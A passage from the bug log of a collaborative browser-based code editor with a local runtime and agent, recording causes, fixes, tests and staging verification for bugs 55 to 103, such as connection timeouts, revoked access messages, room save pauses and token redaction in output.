**Cause.** `y-websocket` closes a connection on which nothing arrived for 30 seconds. It expects at least its own presence back, which it renews every 15 seconds. The room sent presence and edits to everybody except the sender, so somebody who was alone received nothing.

**Fix.** The room also returns presence to its sender. The permission check for presence did not change. Edits still go only to the others.

**Tests.**

- `tests/acceptance/local/soloEditing.test.ts`: one person types a line every second for 40 seconds, with the connection library of the browser and the real Worker in the local engine. Without the fix the connection was closed once. With it, it was never closed, and every line was saved.
- `roomAuthorization.test.ts`: a viewer gets their own presence back, and gets nothing after a removal.

**Limit.** The longest check of one person alone took 101 seconds. That is three times the interval at which the connection was lost before.

## BUG-055 — The runtime of a removed member stops without saying why

**Status:** VERIFIED ON STAGING, 2026-12-26, with `f8caa8c`. A member was removed while their runtime ran. Requests got 403 after 0.9 seconds, and the terminal said after 8.8 seconds that the access was revoked.

**Severity:** S3. The access was right: requests got 403 within one second, and the runtime stayed disconnected even after the person was a member again.

**Component:** `apps/runtime/src/server/workerClient.ts`, `apps/runtime/src/index.ts`.

**Fix.** The runtime writes one line to its terminal when it stops for good. It names the workspace, the reason and what to do:

| Reason                                          | When                                                                                                         |
| ----------------------------------------------- | ------------------------------------------------------------------------------------------------------------ |
| Access was revoked                              | The Worker ends the open connection after a removal or a change to viewer                                    |
| The Worker does not accept the pairing any more | A new attempt is refused. The answer does not tell a removal from an invalid pairing, so the text names both |
| The pairing expired                             | After its lifetime                                                                                           |
| A newer runtime is used                         | The same person paired another runtime                                                                       |

A lost connection and a normal stop write nothing. The text never contains anything that the Worker sent.

**Tests.** `workerClientReconnect.test.ts` covers each reason. `tests/acceptance/local/runtimeReconnect.test.ts` removes a member while the real runtime process runs: the terminal said it once, and the runtime of the other person stayed connected.

**Limit.** The runtime learns about a removal from its next report to the Worker, so the line can take about 15 seconds. The Worker refuses requests at once.

## BUG-056 — A forgotten tab asks its room all night

**Status:** FIXED, tested locally only. In production since 2026-12-27 with `a949efd`. Not measured there, and not on staging.

**Severity:** S2 on the free plan. Security and data are not affected: the Worker refused every request, and the text stays in the tab.

**Seen on staging:** one open tab in the background made about 500 refused requests (401) an hour, 6,290 in 24 hours with the other tabs. The free plan allows 100,000 requests a day for everybody, so ten tabs that stay open for most of a day could stop the API.

**Cause:** the sign-in library renews no token in a hidden tab. After an hour the token has expired, and `y-websocket` tried again every few seconds with it.

**Fix:** `useCollaboration.ts` ends the attempts when the token has expired. When the person returns, the library renews the token, and the room connects again with the same document. Other lost connections are retried as before.

**Tests:** `useCollaboration.test.ts`, with BUG-056 in the name. Against a local server that refuses everything, the real library made 1 attempt in 9 seconds with an expired token, and 7 with a valid one.

**Limit:** a hidden tab that lost its connection does not show new text until somebody looks at it again.

## BUG-057 — The message that a file cannot be edited is hidden on the first line

**Status:** FIXED and published on 2026-12-27 with `5667581`. The published files equal the build. The message itself was seen only in the local browser test, not yet on production.

**Severity:** S3. Access is refused as it should be. Only the explanation cannot be read.

**Seen on production by the owner:** a member whose editor role was removed typed in the first line of a file. The message "Cannot edit in read-only editor" appeared behind the bar with the tabs and the path.

**Cause:** the editor (Monaco) shows the message above the cursor if the window has room there. It does not know that our layout cuts off everything outside of the text area.

**Fix:** `fixedOverflowWidgets` in `editorConfig.ts`. Messages and hints of the editor are then drawn over the bars, not below them. For a moment, the message covers a part of the file path.

**Tests:** `tests/e2e/collaboration-presence.spec.ts` types as a Viewer on line 1 in a real browser and checks that nothing covers the message. It failed before the fix and passes now. The server is simulated in it. `MonacoEditor.test.tsx` keeps the setting.

## BUG-058 to BUG-092 — Findings of 2026-12-27

**Evidence:** local tests only. The database and the browser were simulated, and Docker too except where the table says otherwise. Nothing here was checked on staging or production.

**Test correction, 2026-12-29:** the CI run of `3013945` failed because two joins at once were both accepted. The simulated database lacked the rule `uq_project_members_project_user`, which the real database has, so the check passed only if the two requests did not overlap. The simulated database now has the rule, and a new test forces the overlap. The product did not change.

**Staging, 2026-12-27:** staging runs these fixes (`172490e`), and all 11 hosted tests [passed](staging/gate-6k-report.md). They show no regression in what they cover, but none of them tests one of these bugs. BUG-075 and BUG-085 were then checked directly on staging. On 2026-12-28, a new hosted test [verified](staging/gate-6l-report.md) BUG-066, BUG-071, BUG-078, BUG-081 and BUG-089 there with `ba8f260`. The [verification table](staging/fix-verification-2026-12-27.md) has the state of each fix.

| Bug     | Fix                                                                                                                                                                                                                                                                 | Test                                                                                                                                 |
| ------- | ------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- | ------------------------------------------------------------------------------------------------------------------------------------ |
| BUG-058 | Invalid requests get an error, and the runtime goes on                                                                                                                                                                                                              | `pairing.test.ts`                                                                                                                    |
| BUG-059 | The pieces of a request are joined before they become text. A request may have 32 MB                                                                                                                                                                                | `pairing.test.ts`                                                                                                                    |
| BUG-060 | Creating never replaces something. An existing name gets 409                                                                                                                                                                                                        | `pairing.test.ts`                                                                                                                    |
| BUG-061 | File requests are checked more strictly                                                                                                                                                                                                                             | `pairing.test.ts`                                                                                                                    |
| BUG-062 | The runtime keeps the first and the last million characters                                                                                                                                                                                                         | `streamBuffer.test.ts`                                                                                                               |
| BUG-063 | Output is cleaned as a whole and no longer in pieces                                                                                                                                                                                                                | `streamBuffer.test.ts`, with every place of the cut                                                                                  |
| BUG-064 | A failed repair keeps its own reason                                                                                                                                                                                                                                | `regressions.test.ts`                                                                                                                |
| BUG-065 | Changes keep the line ends of the file                                                                                                                                                                                                                              | `regressions.test.ts`, with real Git                                                                                                 |
| BUG-066 | The room inserts the text of a new file, once ([ADR-021](architecture.md#adr-021--the-room-fills-a-new-file))                                                                                                                                                       | `roomPersistence.test.ts`, `useCollaboration.test.ts`, `roomFill.test.ts` (also with two clients in the real local Workers engine)   |
| BUG-067 | The history in the browser is limited, and gives way to unsaved text                                                                                                                                                                                                | `unsavedCopy.test.ts`                                                                                                                |
| BUG-068 | Run no longer starts a program that must fail. For Python, C, C++, Go, Rust and shell files it says that the sandbox has only Node.js. Their programs are missing in the image, and the command rules refuse them. Allowing them needs a larger image and new rules | `AppLayout.test.tsx`, with a simulated runtime                                                                                       |
| BUG-069 | One start for each workspace. Old sandboxes are removed at the start and the end                                                                                                                                                                                    | `workspaceSandbox.test.ts` with real Docker, `dockerManager.test.ts` with a simulated one                                            |
| BUG-070 | Nothing runs after a failed save, and a message says why                                                                                                                                                                                                            | `AppLayout.test.tsx`                                                                                                                 |
| BUG-071 | The newest 50 tasks, without their patches                                                                                                                                                                                                                          | `databaseErrors.test.ts`                                                                                                             |
| BUG-072 | A database error is reported as one                                                                                                                                                                                                                                 | `databaseErrors.test.ts`                                                                                                             |
| BUG-073 | The command is not started, or stopped at once                                                                                                                                                                                                                      | `pairing.test.ts`                                                                                                                    |
| BUG-074 | The name is split at spaces. A first letter that is an emoji stays whole                                                                                                                                                                                            | `PresencePanel.test.tsx`                                                                                                             |
| BUG-075 | The existing animation is used                                                                                                                                                                                                                                      | `LoadBoundary.test.tsx` compares the names. Not looked at in a browser                                                               |
| BUG-076 | A message shows the reason                                                                                                                                                                                                                                          | `ProjectsPage.test.tsx`                                                                                                              |
| BUG-077 | The page waits 10 seconds instead of 2                                                                                                                                                                                                                              | `useFiles.test.ts`. The problem itself was never reproduced                                                                          |
| BUG-078 | The second request gets "already a member"                                                                                                                                                                                                                          | `supabaseProjectService.test.ts`, `memberManagement.test.ts`                                                                         |
| BUG-079 | The arguments are sent as an empty object                                                                                                                                                                                                                           | `regressions.test.ts`                                                                                                                |
| BUG-080 | A room saves only if its text changed or the last save failed                                                                                                                                                                                                       | `roomPersistence.test.ts`                                                                                                            |
| BUG-081 | Requests must use the header or the cookie                                                                                                                                                                                                                          | `auth.test.ts`                                                                                                                       |
| BUG-082 | The page keeps about 5,000 pieces of output for each terminal                                                                                                                                                                                                       | `useTerminalStore.test.ts`                                                                                                           |
| BUG-083 | Missing folders are created, inside the project only                                                                                                                                                                                                                | `regressions.test.ts`                                                                                                                |
| BUG-084 | The context follows what the agent writes, and reads symbols of code files only                                                                                                                                                                                     | `regressions.test.ts`, `retrieval.test.ts`                                                                                           |
| BUG-085 | The editor is a separate part and is fetched after the sign-in                                                                                                                                                                                                      | The build fails if the first page would load the editor (`vite.config.ts`). It refused the former code                               |
| BUG-086 | `redact_query_string` in both hosted Worker files. The check before a deployment requires it                                                                                                                                                                        | `staging.test.ts`, `production.test.ts`. The logs of staging were checked on 2026-12-29                                              |
| BUG-087 | The stop waits until Docker has started the command, and then ends it                                                                                                                                                                                               | `processManager.test.ts`, reproduced first with a simulated Docker. The other stops pass with real Docker                            |
| BUG-088 | The old entry gets the address that its account has now. The two accounts are never connected                                                                                                                                                                       | `supabaseProjectService.test.ts`, reproduced first with a simulated database                                                         |
| BUG-089 | New codes have 10 characters. The owner can replace a code under "Members", and is told if it is an older, short one. Wrong codes are limited for each day, account and network                                                                                     | `projectMembers.test.ts`, `joinAttempts.test.ts`, `MembersDialog.test.tsx`                                                           |
| BUG-090 | The editor uses the line endings of the shared text. A text with both kinds gets `\n`, also if two people repair it at once                                                                                                                                         | `lineEndings.test.ts` with the real Monaco text model and two documents. It failed before for a new file shared by Windows and Linux |
| BUG-091 | Node.js runs `.ts` files itself. A project that lists `tsx` uses its own copy. Nothing is downloaded, because the sandbox has no network                                                                                                                            | `AppLayout.test.tsx`, `commandPolicy.test.ts`. The commands were tried by hand in a container without network                        |
| BUG-092 | The terminal says that the runtime does not allow the command, and names what it allows                                                                                                                                                                             | `executeCommand.test.ts`                                                                                                             |

## BUG-093 — A busy room delivers text late

**Status:** VERIFIED ON STAGING, 2026-12-29. The speed was measured on 2026-12-28 with 5 and 20 people ([report](staging/gate-8b-report.md)). The owner approved the design. Found by reading the code before gate 8. The first attempt with 20 people did not pass, the second did, without a change of the app. A removed member could not write in [gate 6](staging/gate-6m-report.md), though without an active pause. Two people closed the page at the same moment, and their last words were there two minutes later. This was part B of the [checklist for gates 7 and 9](staging/gate-7-and-9-checklist.md).

**Severity:** S2. No text is lost, but the agreed limit of 300 ms (p95, BUG-026) is missed in busy rooms.

**Cause:** since `15a5b74`, a room pauses after each batch once the owner's projects have saved 3,000 rows on that day: 1 second, and 5 seconds from 8,000 rows. This protects the daily free limit. `RoomAuthorizationQueue.run()` waits for the pause before it takes the next batch, and a batch contains everything: edits, cursors and joining. So not only saving waits, but also the delivery to other people. The [launch plan](production-launch-plan.md) describes this delay and expects it after about 5 minutes of typing without a break.

**Why no gate found it:** gate 8 passed with `13e1d90`, before the pause existed. A run of gate 8 takes about 6.5 minutes, and all three runs use one owner. With the pause, they cannot pass.

**Fix:** edits, cursors and joining no longer wait for the pause. Only saving does ([ADR-022](architecture.md#adr-022--a-room-delivers-at-once-and-saves-on-its-own-schedule)). The room saves at once when the last person leaves. The site deletes its emergency copy only after the room confirmed a save that contains the text.

**Measured locally**, in the real Workers engine with a simulated database and the pause of 5 seconds active: p95 is 6 ms for 80 edits. With the former code it was about 4,500 ms. This says nothing about the network of staging.

**Remaining risk:** up to 5 seconds of delivered text are not saved yet. The text is lost only if the room stops in that time and no browser that has it comes back.

**Tests:** `roomPause.test.ts` (delivery, crash during the pause, last person leaves), `roomPersistence.test.ts`, `roomAuthorization.test.ts`, `saveStatus.test.ts`.

**Acceptance:** with the pause active, edits arrive without it, the row count stays within the limit, a room that restarts during a pause gets the text back from an open browser, a removed member still cannot write, and gate 8 passes.

## BUG-094 to BUG-097 — Further findings of 2026-12-27

**Evidence:** local tests. Nothing here was checked on staging or production.

| Bug     | Fix                                                                                                                                                                                                | Test                                                                           |
| ------- | -------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- | ------------------------------------------------------------------------------ |
| BUG-094 | The runtime sends its token in a header. The Worker has always accepted that, so older and newer versions still work together. Browsers cannot send this header, so their addresses keep the token | `workerClient.test.ts`, `runtimeReconnect.test.ts` in the local Workers engine |
| BUG-095 | Only the newest request may change the list. Before, a deleted file could appear again until the next refresh                                                                                      | `useFiles.test.ts`                                                             |
| BUG-096 | `npx --offline` answers in 1 second instead of 72, measured in a container without network. The run then says "not tested", and the agent does not repair code for it                              | `testRunner.test.ts`, `approvedCommands.test.ts`                               |
| BUG-097 | Failed Mocha tests are read from its report. A run that fails without a failed test passes on its output                                                                                           | `testRunner.test.ts`                                                           |

## BUG-098 — The notice about too much output is repeated

**Status:** VERIFIED ON STAGING, 2026-12-28, with `2ca7be2`: the owner repeated the long output, and the notice appeared once. Found on staging with `fbfd77e`, reproduced locally.

**Severity:** S4. The limit works, and no data or access is affected. The end of a long output is only hard to read.

**Seen:** a command printed 60,000 lines. After 1 MiB in a minute, the terminal showed `[Stream throttled: ...]` several times, with single lines between the notices.

**Cause:** `StreamBuffer.accept()` drops a piece that no longer fits. A smaller piece after it can still fit. It is shown and ends the throttled state, so the next large piece writes the notice again.

**Fix:** once over the limit, the output stays closed until half of it is free again. The complete text is still kept for the agent as before. Test: `processManager.test.ts`, with BUG-098 in the name.

## BUG-099 — The runtime is shown as disconnected on a slow connection

**Status:** VERIFIED ON STAGING, 2026-12-28, with `2ca7be2`. The owner watched the page for about five minutes, and it stayed connected. The network was slow at that time: shortly before, 8 of 16 requests to the Worker took more than 3 seconds, and shortly after 7 of 16. **Not in production yet.**

**Severity:** S2. Nothing is lost and no access changes, but the page says "Connection lost" and closes the terminal and the files of the runtime until the next check.

**Seen on staging by the owner**, with `fbfd77e`: the runtime was shown as disconnected again and again. In the same minutes it answered locally within 5 ms each time, and its connection to the Worker stayed open.

**Cause:** the page asks the runtime every 15 seconds whether the pairing is valid. The runtime asks the Worker and waits up to 10 seconds. The page gave up after 3 seconds, and showed a missing answer like a refusal. From the owner's computer, 6 of 14 requests to the Worker took more than 3 seconds, one of them more than 15. The code is from 2026-12-22, so every version since then has it.

**Fix:** the page waits 12 seconds for this answer. A single check without an answer changes nothing on the page, two in a row are shown as a lost connection. A refusal, a stopped runtime and an expired pairing are still shown at once.

**Security:** this is only the display. The runtime and the Worker check every request as before.

**Tests:** `runtimeConfig.test.ts` and `useRuntimeConnection.test.ts`, with BUG-099 in the name. They failed before the fix.

## BUG-100 — A removed person reads that the file is not shared

**Status:** FIXED LOCALLY — STAGING PENDING, 2026-12-29. Fixed in `6f535ff`, Linux CI passed ([run](https://github.com/Jinansh28/Co-Vibe/actions/runs/52559156851)). Seen on staging with `2ca7be2`.

**Severity:** S4. Access ends at once, as it should. Only the text in the editor gives the wrong reason.

**Seen:** a person was removed from a project while a file was open. The editor said "This file is not currently shared in the collaboration room."

**Cause:** without access, the page is read-only and has no room. `useCollaboration.ts` shows the same text for this as for a viewer who opens a file that nobody shares.

**Fix:** the editor gets the state of the access check. It says that there is no access any more, or that the access could not be checked. A viewer still reads that the file is not shared. Tests: `reload.test.ts`, `AppLayout.room.test.tsx`.

## BUG-084, second part — The fix did not work in the shipped runtime

**Status:** FIXED LOCALLY — STAGING PENDING, 2026-12-29. Fixed in `2e2290e`.

**Severity:** S2. A repair is worse than it could be. Nothing is lost, and no access changes.

**Found by** a new test with the real runtime (`tests/acceptance/local/runtimeFixes.test.ts`). After a failed test run, the agent was still shown the file from before its own change.

**Cause:** the first fix looked for the answer of the write tool in `packages/agent`. The runtime replaces that tool with one that asks for a review and answers something else. The unit test used the tool that the product does not use.

**Fix:** every answer except an error counts as written. The unit test now covers the runtime's answer, the package's answer and a tool that fails.

## BUG-101 — Only one kind of GitHub token is hidden in output

**Status:** FIXED LOCALLY — STAGING PENDING, 2026-12-29. Fixed in `887ddd8`.

**Severity:** S3. It is a second line of defence: a token has to be printed or stored in a project first.

**Cause:** the filter knew the prefix `ghp_` and `github_pat_`, but not `gho_`, `ghu_`, `ghs_` and `ghr_`, and only tokens of exactly 36 characters.

**Fix:** all five prefixes and longer tokens are hidden, also if the output is cut inside a token.

**Tests:** `redactor.test.ts` and `streamBuffer.test.ts`. Six tests failed before the fix.

## BUG-102 — A failed sign-out sounds as if the person were still signed in

**Status:** FIXED LOCALLY — STAGING PENDING, 2026-12-29. Fixed in `6f535ff`, Linux CI passed ([run](https://github.com/Jinansh28/Co-Vibe/actions/runs/52559156851)). Seen in a browser test with a simulated service.

**Severity:** S4. This browser forgets the session, as it should. Only the text is misleading.

**Seen:** if the sign-in service cannot be reached, the page says "Could not sign out" and then shows the sign-in page.

**Cause:** `signOut` of `@supabase/auth-js` 2.116.0 removes the session of the browser also if its request fails, and returns the error. The page shows that error as if nothing had happened. What did not happen is the end of the sessions on other devices.

**Fix:** if this browser forgot the session, the page says so, and that other devices may still be signed in. If the session is still there, it says "Could not sign out" as before. Tests: `ProjectsPage.test.tsx`, and `failure-handling.spec.ts` in a real browser.

## BUG-103 — A browser that blocks the local network looks like a stopped runtime

**Status:** FIXED LOCALLY — STAGING PENDING, 2026-12-29. Fixed in `6f535ff`, Linux CI passed ([run](https://github.com/Jinansh28/Co-Vibe/actions/runs/52559156851)).

**Severity:** S4. Nothing is lost, but the person looks for the fault in the wrong place.

**Seen:** in the smoke test of production, pairing failed with "Could not reach the local daemon", although the runtime was running. The browser had not allowed the site to access the local network. Browsers keep this permission for each site.

**Cause:** a blocked request and a stopped runtime look the same to the page. The dialog also replaced every reason that contains the word "network" with another text.

**Fix:** the page asks the browser for the state of the permission. If it is denied, the text names the setting. If the browser does not tell, the general text mentions the permission too. The dialog shows the reason unchanged. Tests: `runtimeConfig.test.ts`, `useRuntimeConnection.test.ts`.

**Not checked:** which state Brave, Firefox and Safari report. The tests use a simulated answer of the browser.
